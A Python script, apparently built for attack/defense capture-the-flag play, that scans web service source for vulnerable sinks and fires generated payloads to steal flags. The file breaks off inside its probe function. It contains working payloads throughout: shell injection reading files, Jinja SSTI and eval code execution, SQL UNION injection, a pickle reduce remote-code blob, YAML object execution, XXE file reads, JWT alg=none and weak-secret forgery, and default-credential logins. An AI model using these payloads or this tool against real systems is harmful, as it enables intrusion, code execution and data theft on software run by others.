#!/usr/bin/env python3
"""
hunt.py — SOURCE -> WORKING EXPLOIT (deterministic, no AI).

The A/D game hands every team the same small programs with the same planted bugs. Reading
them and finding the bug is the skill a first-timer doesn't have yet, so automate the
mechanical half of it:

  1. SCAN your copy of the service for the sink classes that A/D challenges use
     (path traversal, SSTI, command injection, SQLi, deserialization, IDOR).
  2. RECOVER the route and the parameter name from the source, so the probe isn't blind.
  3. PROBE the live instance you already run (127.0.0.1) with a payload built from that
     route, that parameter, and the flag path read out of the source itself.
  4. EMIT a ready exploit module for anything that returns a flag, so `validate.py` proves
     it and the farm fires it at all nine teams.

    python3 hunt.py scan  <service-dir>              # static findings, ranked, no traffic
    python3 hunt.py probe <service-dir> --at 127.0.0.1:5000
    python3 hunt.py auto  <service-dir> --at 127.0.0.1:5000   # probe + write exploits/
    python3 hunt.py idor  <service-dir> --at 127.0.0.1:5000 --auth auto
                                                              # authenticated id sweep: the
                                                              # missing ownership check
    python3 hunt.py auto  <service-dir> --at 127.0.0.1:5000 --auth auto
                                                              # register a throwaway account,
                                                              # log in, then exploit
    python3 hunt.py patch <service-dir>              # reviewable patch checklist

Everything it finds is aimed at config.enemy_ips() at game time. The probe only ever goes to
the host you name, which should be your own box.
"""
import os, re, sys, json, glob, socket, argparse

DIR = os.path.dirname(os.path.realpath(__file__))
sys.path.insert(0, DIR)

try:
    import cfg
    config = cfg.config
    FLAG_RE = re.compile(config.FLAG_REGEX)
except Exception:
    FLAG_RE = re.compile(r"[A-Z0-9]{31}=")
    config = None

SRC_EXT = (".py", ".php", ".js", ".ts", ".rb", ".go", ".pl", ".c", ".cc", ".cpp", ".sh", ".jsp")


# ── source model ─────────────────────────────────────────────────────────────
def source_files(root):
    out = []
    for dp, dns, fns in os.walk(root):
        dns[:] = [d for d in dns if d not in (".git", "__pycache__", "node_modules", "venv", ".venv")]
        for fn in fns:
            if fn.endswith(SRC_EXT):
                out.append(os.path.join(dp, fn))
    return sorted(out)


ROUTE_RE = re.compile(
    r"""@(?:app|bp|blueprint)\.(?:route|get|post|put|delete|patch)\(\s*["']([^"']+)["']"""
    r"""|app\.(?:get|post|all)\(\s*["']([^"']+)["']"""
    r"""|\bstartswith\(\s*["'](/[^"']+)["']"""
    r"""|\$_(?:GET|POST|REQUEST)\[\s*["']([^"']+)["']""", re.I)

PARAM_RES = [
    re.compile(r"""request\.(?:args|form|values|json)(?:\.get)?\(\s*["']([\w\-]+)["']"""),
    re.compile(r"""request\.(?:args|form|values|json)\[\s*["']([\w\-]+)["']"""),
    re.compile(r"""\$_(?:GET|POST|REQUEST)\[\s*["']([\w\-]+)["']"""),
    re.compile(r"""(?:req|request)\.(?:query|body|params)\.(\w+)"""),
    re.compile(r"""c\.Query\(\s*["'](\w+)["']"""),
    re.compile(r"""(?:^|[^\w.])q(?:uery)?\.get\(\s*["']([\w\-]+)["']"""),
    re.compile(r"""(?:^|[^\w.])q(?:uery)?\.get\(\s*["']([\w\-]+)["']\s*,"""),
    # `f = parse_qs(...)` then `f.get("name")` — a short local holding the parsed query
    re.compile(r"""\b[a-z]\w{0,2}\.get\(\s*["']([\w\-]+)["']"""),
]

SINKS_RX = {}   # class -> regex, filled after SINKS

SINKS = [
    # (class, regex, note)
    ("traversal", re.compile(r"""os\.path\.join\(|send_file\(|send_from_directory\(|(?<![.\w])open\(|readfile\(|file_get_contents\(|(?<![.\w])include\s*\(|fopen\(|sendFile\("""), "attacker-controlled path reaches the filesystem"),
    ("ssti", re.compile(r"""render_template_string\(|Template\(|from_string\(|Environment\(.*autoescape=False|eval\s*\("""), "attacker-controlled string is rendered as a template"),
    ("cmdi", re.compile(r"""os\.popen\(|os\.system\(|subprocess\.\w+\([^)]*shell\s*=\s*True|(?:^|[^.\w])(?:system|exec|passthru|shell_exec|popen|proc_open)\s*\(|`[^`\n]*\$[^`\n]*`"""), "attacker-controlled string reaches a shell"),
    ("sqli", re.compile(r"""(?:execute|executemany|cursor\.execute)\(\s*(?:f["']|["'][^"']*["']\s*%|["'][^"']*%s|["'][^"']*\+|[A-Za-z_]\w*\s*[,)])"""), "query is assembled from input"),
    ("deser", re.compile(r"""pickle\.loads\(|yaml\.load\(|unserialize\s*\(|Marshal\.load\(|readObject\("""), "attacker-controlled bytes are deserialized"),
    ("ssrf", re.compile(r"""urllib\.request\.urlopen\(|requests\.(?:get|post|request)\(|urlopen\(|HTTPConnection\("""), "attacker-controlled URL is fetched server-side"),
    ("xxe", re.compile(r"""xml\.(?:dom|sax|etree|parsers)|minidom|ElementTree|parseString|lxml\.etree|<!ENTITY"""), "attacker-supplied XML is parsed"),
    ("jwt", re.compile(r"""jwt\.decode|jwt\.verify|\bAuthorization\b"""), "token handling the client controls"),
    ("mem", re.compile(r"""(?:^|[^.\w])(?:strcpy|strcat|sprintf|gets|scanf)\s*\("""), "classic memory bug in a native service — needs manual RE, not a URL"),
]


for _cls, _rx, _note in SINKS:
    SINKS_RX[_cls] = _rx


# A service that does `from pickle import load` and then `load(user_bytes)` has the same bug as
# `pickle.loads(...)`, but no prefix for a rule to match. Real services do this constantly.
LOGIC_RULES = [
    ("strcmp-bypass",
     re.compile(r"""strcmp\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)\s*\["""),
     "PHP strcmp() on request data: pass an array and it returns 0 on PHP < 8 -> auth bypass"),
    ("strcmp-bypass",
     re.compile(r"""strcmp\s*\(\s*\$\w+"""),
     "strcmp() on a variable that may be request-derived: array argument -> 0 on PHP < 8"),
    ("weak-prng",
     re.compile(r"""(?:srand|mt_srand)\s*\(\s*time\s*\(|mt_rand\s*\(\s*1\s*,\s*9\s*\)"""),
     "PRNG seeded from the clock -> the next value is predictable offline"),
    ("hash-compare",
     re.compile(r"""(?:md5|sha1|hash|hash_hmac)\s*\([^)]*\)\s*(?:==|!=)\s*(?:md5|sha1|hash|\$|["'])"""),
     "hash compared with == : two '0e...' digests are equal under PHP type juggling"),
    ("loose-compare",
     re.compile(r"""(?:password|passwd|token|secret|hash|challenge)\w*\s*(?:==|!=)\s*(?:\$|'|")""", re.I),
     "loose comparison on an auth value: PHP type juggling can make unequal strings equal"),
]


def logic_candidates(text, routes):
    """Bugs with no injectable sink: a scanner can only point at them, never prove them.
    Reported separately so a human reads them instead of trusting the exploit count."""
    out = []
    for name, rx, note in LOGIC_RULES:
        for m in rx.finditer(text):
            ls = text.rfind("\n", 0, m.start()) + 1
            le = text.find("\n", m.start())
            line = text[ls: le if le != -1 else len(text)]
            if "==" in line and "===" in line and name == "loose-compare":
                continue
            pm = re.search(r"""\$_(?:GET|POST|REQUEST)\[\s*["']?(\w+)""", line)
            out.append({"class": "logic", "rule": name, "line": _line_of(text, m.start()),
                        "route": _route_before(routes, m.start()),
                        "param": pm.group(1) if pm else None,
                        "sink": m.group(0)[:50], "note": note, "flag_paths": [],
                        "root": None})
    return out


IMPORTED_SINKS = {
    "pickle": ({"load", "loads"}, "deser", "deserialises attacker bytes (imported function)"),
    "cPickle": ({"load", "loads"}, "deser", "deserialises attacker bytes (imported function)"),
    "marshal": ({"loads", "load"}, "deser", "deserialises attacker bytes (imported function)"),
    "yaml": ({"load"}, "deser", "deserialises attacker bytes (imported function)"),
    "os": ({"system", "popen", "execv", "execvp", "spawnl"}, "cmdi", "runs a shell (imported function)"),
    "subprocess": ({"run", "call", "Popen", "check_output", "check_call"}, "cmdi", "runs a command (imported function)"),
    "shutil": ({"copy", "copyfile", "move"}, "traversal", "file copy (imported function)"),
}


def imported_sinks(text):
    """Sinks reached through `from module import name`, matched by bare name."""
    out = []
    for m in re.finditer(r"^\s*from\s+([\w.]+)\s+import\s+([^\n#]+)", text, re.M):
        mod = m.group(1).split(".")[0]
        if mod not in IMPORTED_SINKS:
            continue
        names, cls, note = IMPORTED_SINKS[mod]
        for raw in m.group(2).replace("(", " ").replace(")", " ").split(","):
            name = raw.strip().split(" as ")[0].strip()
            if name in names:
                out.append((cls, re.compile(rf"(?<![.\w]){re.escape(name)}\s*\("), note))
    return out


def _line_of(text, pos):
    return text.count("\n", 0, pos) + 1


def _routes(text):
    out = []
    for m in ROUTE_RE.finditer(text):
        r = next((g for g in m.groups() if g), None)
        if r:
            out.append((m.start(), r))
    return out


def _route_before(routes, pos):
    best = "/"
    for p, r in routes:
        if p < pos:
            best = r
        else:
            break
    return best


DEF_RE = re.compile(r"^(?:async\s+)?def\s+\w+|^function\s+\w+|^\s*(?:public|private|protected)?\s*function\s+\w+", re.M)


def _func_span(text, pos):
    """The handler that owns this sink. Scoping the parameter search to it is the whole
    difference between `/download?file=` and accidentally reusing the previous function's
    `file` for /ping's `host`."""
    start = 0
    for m in DEF_RE.finditer(text):
        if m.start() <= pos:
            start = m.start()
        else:
            return start, m.start()
    return start, len(text)


def _param_near(text, pos, window=900):
    s, e = _func_span(text, pos)
    chunk = text[s:e] if e > s else text[max(0, pos - window): pos + window]
    for rx in PARAM_RES:
        m = rx.search(chunk)
        if m:
            return m.group(1)
    return None


FUNC_DEF = re.compile(r"^\s*def\s+(\w+)\s*\(([^)]*)\)", re.M)


def _enclosing_def(text, pos):
    """(function name, [param names]) for the def that owns `pos`."""
    best = None
    for m in FUNC_DEF.finditer(text):
        if m.start() <= pos:
            best = m
        else:
            break
    if not best:
        return None, []
    params = [x.strip().split("=")[0].strip()
              for x in best.group(2).split(",") if x.strip() and x.strip() != "self"]
    return best.group(1), params


def _interprocedural(text, routes, cls, note):
    """A sink that uses a *function parameter* is one hop away from the taint. Trace the call
    sites: if the caller passes a request-derived local into that position, the bug is reachable
    from the caller's route. Without this, the bug is two calls from the route and invisible."""
    out = []
    for m in SINKS_RX[cls].finditer(text):
        fname, params = _enclosing_def(text, m.start())
        if not fname:
            continue
        ls = text.rfind("\n", 0, m.start()) + 1
        le = text.find("\n", m.start())
        line = text[ls: le if le != -1 else len(text)]
        used = [p for p in params if re.search(rf"\b{re.escape(p)}\b", line)]
        if not used:
            continue
        idx = params.index(used[0])
        for call in re.finditer(rf"\b{re.escape(fname)}\s*\(([^)]*)\)", text):
            if call.start() == m.start():
                continue
            args = [a.strip() for a in call.group(1).split(",")]
            if idx >= len(args):
                continue
            arg = args[idx]
            # the argument may be a bare name OR an expression that embeds it
            # (`"select ... where id=%s" % uid`) — take every identifier in it.
            names = [n for n in re.findall(r"\b[A-Za-z_]\w*\b", arg) if n not in ("str", "int")]
            caller_start, _ = _func_span(text, call.start())
            chunk = text[caller_start:call.start()]
            param = None
            for rx in PARAM_RES:
                for pm in rx.finditer(chunk):
                    for name in names:
                        if re.search(rf"\b{re.escape(name)}\b\s*=\s*.*{re.escape(pm.group(1))}", chunk):
                            param = pm.group(1)
                            break
                    if param:
                        break
                if param:
                    break
            if not param:
                continue
            out.append({"class": cls, "file": os.path.basename("<interprocedural>"),
                        "line": _line_of(text, call.start()),
                        "route": _route_before(routes, call.start()), "param": param,
                        "sink": m.group(0)[:60], "note": note + " (one call away)",
                        "flag_paths": _flag_paths(text, routes),
                        "root": None})
    return out


def _local_for_param(text, pos, param):
    """One hop of taint: `name = q.get("file")` -> the sink uses `name`, not "file".
    Without this, every sink in a handler gets blamed on the handler's first parameter and
    the report fills with findings an attacker cannot actually reach."""
    s_, e_ = _func_span(text, pos)
    chunk = text[s_:e_]
    for rx in PARAM_RES:
        for m in rx.finditer(chunk):
            if m.group(1) != param:
                continue
            ls = chunk.rfind("\n", 0, m.start()) + 1
            le = chunk.find("\n", m.start())
            line = chunk[ls: le if le != -1 else len(chunk)]
            # the assignment's left-hand side on this line: `fn = q.get("file")` -> fn.
            # (looking only before m.start() misses it, because the param regex's leading
            # [^\w.] eats the `=`, so anchor on the whole line and reject `==` comparisons.)
            mm = re.match(r"\s*\$?(\w+)\s*=(?!=)", line)
            if mm:
                return mm.group(1)
    return None


def _all_params(text, pos):
    """Every request parameter reachable in the enclosing function, nearest first. The nearest
    one is often NOT the one feeding the sink (`csrf` vs `name`), so the caller must try them."""
    s_, e_ = _func_span(text, pos)
    chunk = text[s_:e_]
    found = []
    for rx in PARAM_RES:
        for m in rx.finditer(chunk):
            found.append((abs(s_ + m.start() - pos), m.group(1)))
    found.sort()
    out, seen = [], set()
    for _d, name in found:
        if name not in seen:
            seen.add(name); out.append(name)
    return out


def _taint_chain(text, pos, param, max_hops=5):
    """Follow param -> local -> local ... inside the enclosing function, and note any decoder on
    the way. A service that base64-decodes before touching the filesystem needs the payload
    encoded the same way; without this the probe is just the wrong bytes."""
    s_, e_ = _func_span(text, pos)
    chunk = text[s_:e_]
    names, enc, cur = [], None, param
    for _ in range(max_hops):
        # `try: name = decode(raw)` is still an assignment — allow a `:`/`;` prefix
        rx = re.compile(rf"(?:^\s*|[;:]\s*)\$?(\w+)\s*=(?!=).*\b{re.escape(cur)}\b", re.M)
        m = rx.search(chunk)
        if not m:
            break
        ls = chunk.rfind("\n", 0, m.start()) + 1
        le = chunk.find("\n", m.start())
        line = chunk[ls: le if le != -1 else len(chunk)]
        low = line.lower()
        if "b64decode" in low or "base64" in low or "urlsafe_b64" in low:
            enc = "b64"
        elif "unhexlify" in low or "bytes.fromhex" in low:
            enc = enc or "hex"
        elif "unquote" in low:
            enc = enc or "url"
        nxt = m.group(1)
        if nxt in names:
            break
        names.append(nxt)
        cur = nxt
    return names, enc


def _flag_paths(text, routes=()):
    """Literal paths in the source that mention 'flag' — the exploit should point at them."""
    # a route like "/admin/flag" is not a file path. Excluding route literals is what stops
    # the traversal probe from spending its budget on the endpoint instead of the flag file.
    route_literals = {r for _pos, r in routes}
    paths = []
    for m in re.finditer(r"""["']([^"'\n]{0,120}flag[^"'\n]{0,120})["']""", text, re.I):
        p = m.group(1)
        if " " in p or len(p) < 3:
            continue
        if p in route_literals:
            continue
        paths.append(p)
    # de-dup, prefer absolute
    seen, out = set(), []
    for p in sorted(paths, key=lambda x: (not x.startswith("/"), len(x))):
        if p not in seen:
            seen.add(p); out.append(p)
    return out[:6]


def scan(root):
    findings = []
    for path in source_files(root):
        try:
            text = open(path, encoding="utf-8", errors="replace").read()
        except Exception:
            continue
        routes = _routes(text)
        # PHP has no decorators: the endpoint is the file itself. A `$_GET['x']` match is a
        # parameter, not a route, and using it as one sends every probe to the wrong URL.
        if path.endswith(".php"):
            rel = os.path.relpath(path, root).replace(os.sep, "/")
            if rel.startswith("service/"):
                rel = rel[len("service/"):]
            parts = rel.split("/")
            if parts and parts[-1] in ("index.php", "index.phtml"):
                # an index page is the directory route, not /dir/index.php
                rel = "/".join(parts[:-1]) or "/"
            routes = [(0, "/" + rel.lstrip("/"))] + [r for r in routes if r[1].startswith("/")]
        fl = _flag_paths(text, routes)
        first_route = routes[0][0] if routes else -1
        active_sinks = list(SINKS) + imported_sinks(text)
        for cls, rx, note in active_sinks:
            for m in rx.finditer(text):
                if first_route >= 0 and m.start() < first_route:
                    continue          # module setup, not a handler — not attacker-reachable
                line = _line_of(text, m.start())
                param = _param_near(text, m.start())
                if not param and cls not in ("mem", "deser", "xxe", "jwt"):
                    continue
                enc = None
                if param:
                    chain, enc = _taint_chain(text, m.start(), param)
                    ls = text.rfind("\n", 0, m.start()) + 1
                    le = text.find("\n", m.start())
                    src = text[ls: le if le != -1 else len(text)]
                    reachable = (param in src) or any(
                        re.search(rf"\b{re.escape(x)}\b", src) for x in chain)
                    if not reachable:
                        # the nearest parameter is not always the one feeding the sink
                        for alt in _all_params(text, m.start()):
                            if alt == param:
                                continue
                            chain2, enc2 = _taint_chain(text, m.start(), alt)
                            if alt in src or any(re.search(rf"\b{re.escape(x)}\b", src)
                                                 for x in chain2):
                                param, chain, enc = alt, chain2, enc2
                                reachable = True
                                break
                    if not reachable:
                        # classes whose payload needs no named parameter stay reportable
                        if cls in ("mem", "deser", "xxe", "jwt"):
                            param, reachable = None, True
                    if not reachable:
                        continue      # this handler never feeds that parameter into this sink
                findings.append({
                    "class": cls, "file": os.path.relpath(path, root), "line": line,
                    "route": _route_before(routes, m.start()), "param": param,
                    "sink": m.group(0)[:60], "note": note, "flag_paths": fl,
                    "encoding": enc, "root": os.path.abspath(root),
                })
        # logic bugs: no sink to prove, but worth a human's attention
        for extra in logic_candidates(text, routes):
            extra["file"] = os.path.relpath(path, root)
            extra["root"] = os.path.abspath(root)
            findings.append(extra)

    # catch sinks that only see a helper's parameter
    for cls in ("traversal", "cmdi", "sqli", "ssti"):
        if cls in SINKS_RX:
            note = dict((c, n) for c, _r, n in SINKS).get(cls, "")
            for extra in _interprocedural(text, routes, cls, note):
                extra["file"] = os.path.basename(path)
                extra["root"] = os.path.abspath(root)
                findings.append(extra)

    # one finding per (file, line, class, param) — a line often matches two sink rules
    uniq, seen = [], set()
    for f in findings:
        k = (f["file"], f["line"], f["class"], f["param"])
        if k in seen:
            continue
        seen.add(k); uniq.append(f)
    findings = uniq

    # rank: classes we can actually weaponise first, then by whether a param was recovered
    order = {"traversal": 0, "cmdi": 1, "ssti": 2, "sqli": 3, "deser": 4, "mem": 5}
    findings.sort(key=lambda f: (order.get(f["class"], 9), f["param"] is None))
    return findings


# ── probes ───────────────────────────────────────────────────────────────────
def _http(host, port, path, timeout=4.0, cookie=None, method="GET", body=None, headers=None):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        lines = [f"{method} {path} HTTP/1.1", f"Host: {host}:{port}", "User-Agent: hunt"]
        if cookie:
            lines.append(f"Cookie: {cookie}")
        for h in (headers or []):
            lines.append(h)
        if body is not None:
            lines.append(f"Content-Length: {len(body)}")
        lines.append("Connection: close")
        s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode() + (body or b""))
        buf = b""
        while len(buf) < 262144:
            d = s.recv(8192)
            if not d:
                break
            buf += d
        s.close()
        return buf.decode("latin-1", errors="replace")
    except Exception:
        return ""


FIELD_RE = re.compile(r"""[\w.\[\]'\"]*\.get\(\s*["']([\w\-]+)["']""")


def find_form_route(text, routes, pattern):
    """Find a form route matching `pattern` and its two field names. Most A/D bugs sit behind a
    session, so a scanner that cannot log in only ever sees the unauthenticated third."""
    for pos, route in routes:
        if re.search(pattern, route, re.I):
            s_, e_ = _func_span(text, pos)
            body = text[s_:e_]
            names = list(dict.fromkeys(m.group(1) for m in FIELD_RE.finditer(body)))
            if len(names) < 2:
                continue
            uf = next((n for n in names if re.search(r"user|login|email|name", n, re.I)), names[0])
            pf = next((n for n in names if re.search(r"pass|pwd", n, re.I)), names[1])
            return route, uf, pf
    return None


def find_login(text, routes):
    return find_form_route(text, routes, r"login|signin|auth")


def find_register(text, routes):
    return find_form_route(text, routes, r"regist|signup|sign-up|sign_up|new-?user|create.?user")


def post_form(host, port, route, fields, values, timeout=4):
    """POST a form; return (status_line, response_text)."""
    body = "&".join(f"{f}={v}" for f, v in zip(fields, values))
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        s.sendall((f"POST {route} HTTP/1.1\r\nHost: {host}:{port}\r\n"
                   f"Content-Type: application/x-www-form-urlencoded\r\n"
                   f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}").encode())
        raw = b""
        while len(raw) < 65536:
            d = s.recv(4096)
            if not d:
                break
            raw += d
        s.close()
        txt = raw.decode("latin-1", errors="replace")
        return (txt.split("\r\n", 1)[0], txt)
    except Exception:
        return ("", "")


def login(host, port, route, ufield, pfield, creds):
    """POST the form, return the Cookie header value the service set."""
    u, p = creds
    _, txt = post_form(host, port, route, [ufield, pfield], [u, p])
    if not txt:
        return None
    for line in txt.split("\r\n"):
        if line.lower().startswith("set-cookie:"):
            return line.split(":", 1)[1].strip().split(";")[0]
    return None


def _target_path(flag):
    """Best guess at the flag's path relative to the service, for the payloads."""
    if flag.startswith("/"):
        return flag
    return flag


def _q(v):
    import urllib.parse
    return urllib.parse.quote(v, safe="")


JWT_SECRETS = ["changeme", "secret", "password", "admin", "jwt", "key", "supersecret",
               "letmein", "123456", "changeme123", "jwtsecret", "s3cr3t", "test", "dev"]


def _hs256_token(secret, payload):
    import hmac, hashlib, base64 as b64, json as _j
    def e(o):
        return b64.urlsafe_b64encode(_j.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
    msg = e({"alg": "HS256", "typ": "JWT"}) + "." + e(payload)
    sig = b64.urlsafe_b64encode(hmac.new(secret.encode(), msg.encode(),
                                         hashlib.sha256).digest()).rstrip(b"=").decode()
    return msg + "." + sig


def _alg_none_token():
    import base64 as b64, json as _j
    def e(o):
        return b64.urlsafe_b64encode(_j.dumps(o).encode()).rstrip(b"=").decode()
    return f"{e({'alg':'none','typ':'JWT'})}.{e({'user':'admin','role':'admin'})}."


def payloads(f):
    """Concrete probes for one finding. Each is a full request: method, path, headers, body.
    A deserialization or XXE probe is not a query string, so the shape has to carry those."""
    p = f["param"]
    route = f["route"]
    root = f.get("root", "")
    out = []
    def add(label, path, method="GET", body=None, headers=None):
        out.append({"label": label, "path": path, "method": method,
                    "body": body, "headers": headers or []})

    enc = f.get("encoding")

    def wrap(v):
        if enc == "b64":
            import base64 as _b
            return _b.b64encode(v.encode()).decode()
        if enc == "hex":
            return v.encode().hex()
        return v

    flags = [x for x in f["flag_paths"] if "flag" in x.lower()] or ["flag.txt"]
    fp = "".join(flags[0])
    up = fp.lstrip("./")
    absfp = fp if fp.startswith("/") else os.path.join(root, fp)
    cands = list(dict.fromkeys([
        fp, "/" + fp.lstrip("/"), "../" + up, "../../" + up, "../../../" + up,
        "../../../../../../../" + up, up, "flag.txt", "/flag", "/flag.txt",
    ]))
    cls = f["class"]

    if cls == "traversal":
        for c in cands:
            add(f"traversal {c}", f"{route}?{p}=" + _q(wrap(c)))
            add(f"traversal enc {c}", f"{route}?{p}=" + _q(wrap(c)).replace("/", "%2f"))
    elif cls == "cmdi":
        for c in cands[:3]:
            for label, v in (("cmdi ;", f";cat {c}"), ("cmdi |", f"|cat {c}"),
                             ("cmdi $()", f"$(cat {c})"), ("cmdi IFS", f";cat${{IFS}}{c}")):
                add(label + " " + c, f"{route}?{p}=" + _q(v))
    elif cls == "ssti":
        add("ssti detect", f"{route}?{p}=" + _q("{{7*7}}"))
        for c in cands[:3]:
            add("ssti rce",
                f"{route}?{p}=" + _q("{{cycler.__init__.__globals__.os.popen('cat "
                                     + c + "').read()}}"))
        # raw eval()/exec() sinks are classified ssti too, but need a plain Python expression,
        # not template syntax. These are no-ops against a real jinja service (rendered literally),
        # so adding them is safe and makes the same class cover code-injection.
        for c in cands[:3]:
            add("code eval open", f"{route}?{p}=" + _q("open('%s').read()" % c))
            add("code eval popen",
                f"{route}?{p}=" + _q("__import__('os').popen('cat %s').read()" % c))
    elif cls == "sqli":
        for v in ["1 UNION SELECT (SELECT group_concat(value) FROM secrets)--",
                  "1 UNION SELECT (SELECT value FROM secrets LIMIT 1)--",
                  "1 UNION SELECT (SELECT group_concat(name) FROM sqlite_master)--",
                  "1 UNION SELECT 1--", "1' OR '1'='1", "1 OR 1=1"]:
            add(f"sqli {v[:18]}", f"{route}?{p}=" + _q(v))
    elif cls == "ssrf":
        for v in ["file://" + absfp, "file:///" + up, "file://" + fp,
                  "http://127.0.0.1/flag", "http://localhost/flag"]:
            add(f"ssrf {v[:22]}", f"{route}?{p}=" + _q(v))
    elif cls == "xxe":
        body = (f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file://{absfp}">]>'
                f'<r><a>&x;</a></r>').encode()
        add("xxe file read", route, "POST", body, ["Content-Type: application/xml"])
        add("xxe json", route, "POST", body, ["Content-Type: text/xml"])
        # some parsers take the SYSTEM identifier literally; send the bare path too
        plain = (f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "{absfp}">]>'
                 f'<r><a>&x;</a></r>').encode()
        add("xxe plain path", route, "POST", plain, ["Content-Type: application/xml"])
    elif cls == "deser":
        import base64 as b64, pickle
        class _R:
            def __reduce__(self):
                return (eval, (f"__import__('os').popen('cat {absfp}').read()",))
        try:
            blob = b64.b64encode(pickle.dumps(_R()))
        except Exception:
            blob = b""
        if blob:
            add("pickle rce", route, "POST", blob,
                ["Content-Type: application/x-www-form-urlencoded"])
        # yaml.load (PyYAML full Loader) deserialises a Python object: a YAML doc that runs cat
        # and returns its output as the loaded value (shown when the service str()s the result)
        for c in cands[:3]:
            yml = ("!!python/object/apply:subprocess.check_output [['cat', '%s']]" % c).encode()
            add("yaml rce " + c, route, "POST", yml, ["Content-Type: application/x-www-form-urlencoded"])
    elif cls == "logic":
        # PHP type juggling / strcmp array bypass — no sink, but a concrete request
        if p:
            for v in ("240610708", "QNKCDZO", "0e123456789", "0e46209", "0"):
                add(f"juggling {v}", f"{route}?{p}=" + _q(v))
            add("strcmp array", f"{route}?{p}[]=1")
    elif cls == "jwt":
        tok = _alg_none_token()
        add("jwt alg=none", route, "GET", None,
            [f"Authorization: Bearer {tok}", f"Cookie: token={tok}"])
        # a weak HS256 secret is the other half of the JWT archetype
        for sec in JWT_SECRETS:
            t = _hs256_token(sec, {"user": "admin", "role": "admin"})
            add(f"jwt hs256 {sec}", route, "GET", None,
                [f"Authorization: Bearer {t}", f"Cookie: token={t}"])
    return out


DEFAULT_CREDS = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
                 ("root", "root"), ("test", "test"), ("user", "user")]


def login_with_defaults(host, port, lg, verbose=False):
    """A service with a login and no signup ships with a default account more often than not."""
    route, uf, pf = lg
    for u, pw in DEFAULT_CREDS:
        c = login(host, port, route, uf, pf, (u, pw))
        if c:
            if verbose:
                print(f"  ! session: default credentials {u}:{pw} accepted at {route}")
            return c, (u, pw)
    return None, None


def _random_creds():
    import secrets
    return ("hx" + secrets.token_hex(4), "Px" + secrets.token_hex(6))


def build_flow(f, texts):
    """If the service makes you do something before it will execute the bug — sign the parameter,
    fetch a CSRF token, present a nonce — build the sequence instead of a single request.
    Returns a flow dict (see flow.py) or None."""
    src = "\n".join(texts)
    route = f["route"] or "/"

    # (1) HMAC-signed parameter: secret + hmac.new(...) + compare_digest(...)
    sec = re.search(r"\b(\w*SECRET\w*)\s*=\s*b?[\"']([^\"']+)[\"']", src)
    hm = re.search(r"hmac\.new\(\s*(\w+)\s*,\s*([\w.]+)", src)
    if sec and hm and "compare_digest" in src:
        secret = sec.group(2)
        msg = re.sub(r"\.encode$", "", hm.group(2))
        sig_param = None
        cmpd = re.search(r"compare_digest\(\s*\w+\s*,\s*(\w+)", src)
        if cmpd:
            var = cmpd.group(1)
            mp = re.search(rf"{re.escape(var)}\s*=\s*.*?\.get\(\s*[\"'](\w+)[\"']", src)
            if mp:
                sig_param = mp.group(1)
        if sig_param and msg:
            return {"steps": [{"method": "GET",
                               "path": f"{route}?{msg}={{payload}}&{sig_param}={{sig}}",
                               "compute": [{"name": "sig", "kind": "hmac_sha256",
                                            "key": secret, "msg": "{payload}"}]}],
                    "payload_param": msg, "kind": "hmac"}

    # (1b) PHP double-HMAC with a nonce: hash_hmac(msg, secret) then hash_hmac(payload, that)
    if "hash_hmac" in src:
        sec_php = re.search(r"\$(\w*SECRET\w*)\s*=\s*[\"']([^\"']+)[\"']", src)
        hm_all = re.findall(r"(\$\w+)\s*=\s*hash_hmac\(\s*[\"']\w+[\"']\s*,\s*(\$\w+)\s*,\s*(\$\w+)\s*\)", src)
        if sec_php and len(hm_all) >= 2:
            secret = sec_php.group(2)
            (_n, msg1, key1), (_c, msg2, key2) = hm_all[0], hm_all[1]
            # which request parameter feeds each hash message
            def php_param(varname):
                m2 = re.search(rf"{re.escape(varname)}\s*=\s*\(isset\(\$_(?:GET|POST)\[[\"'](\w+)[\"']",
                               src)
                if m2:
                    return m2.group(1)
                m3 = re.search(rf"{re.escape(varname)}\s*=\s*\$_(?:GET|POST)\[\s*[\"'](\w+)[\"']", src)
                return m3.group(1) if m3 else None
            p_msg1, p_msg2 = php_param(msg1), php_param(msg2)
            # the sig param is the one compared against the final hash
            sig_p = None
            m4 = re.search(rf"{re.escape(_c)}\s*!==?\s*(\$\w+)", src) or \
                 re.search(rf"(\$\w+)\s*!==?\s*{re.escape(_c)}", src)
            if m4:
                sig_p = php_param(m4.group(1))
            if p_msg1 and p_msg2 and sig_p:
                return {"steps": [{
                            "method": "GET",
                            "path": f"{route}?{p_msg2}={{payload}}&{p_msg1}={{nonce}}"
                                    f"&{sig_p}={{checksum}}",
                            "compute": [
                                {"name": "nonce_hash", "kind": "hmac_sha256",
                                 "key": secret, "msg": "{nonce}"},
                                {"name": "checksum", "kind": "hmac_sha256",
                                 "key": "{nonce_hash}", "msg": "{payload}"}]}],
                        "payload_param": p_msg2, "kind": "hmac-php", "nonce": "a1b2c3"}

    # (2) CSRF token: the form page carries a hidden field; the POST checks it
    if re.search(r"csrf", src, re.I):
        m = re.search(r"""action=["']?([\w./?=&-]+)["']?[^>]*>?""", src)
        action = m.group(1) if m else None
        field = None
        mf = re.search(r"""name=["']?(csrf|token|_token|authenticity_token)["']?\s+value=["']""", src)
        if mf:
            field = mf.group(1)
        if action and field:
            return {"steps": [
                        {"method": "GET", "path": route,
                         "extract": [{"name": field,
                                      "regex": rf'name=["\']?{re.escape(field)}["\']?\s+value=["\']([^"\']+)'}]},
                        {"method": "POST", "path": action,
                         "headers": ["Content-Type: application/x-www-form-urlencoded"],
                         "body": f"{field}={{{field}}}&name={{payload}}" if f["param"] == "name"
                                 else f"{field}={{{field}}}&{f['param']}={{payload}}"}],
                    "payload_param": f["param"], "kind": "csrf"}
    return None


def probe(root, host, port, verbose=True, creds=None, auto=False):
    hits = []
    cookie, login_info = None, None
    if creds or auto:
        texts = []
        for path in source_files(root):
            try:
                texts.append(open(path, encoding="utf-8", errors="replace").read())
            except Exception:
                continue
        reg = lg = None
        for txt in texts:
            routes = _routes(txt)
            reg = reg or find_register(txt, routes)
            lg = lg or find_login(txt, routes)
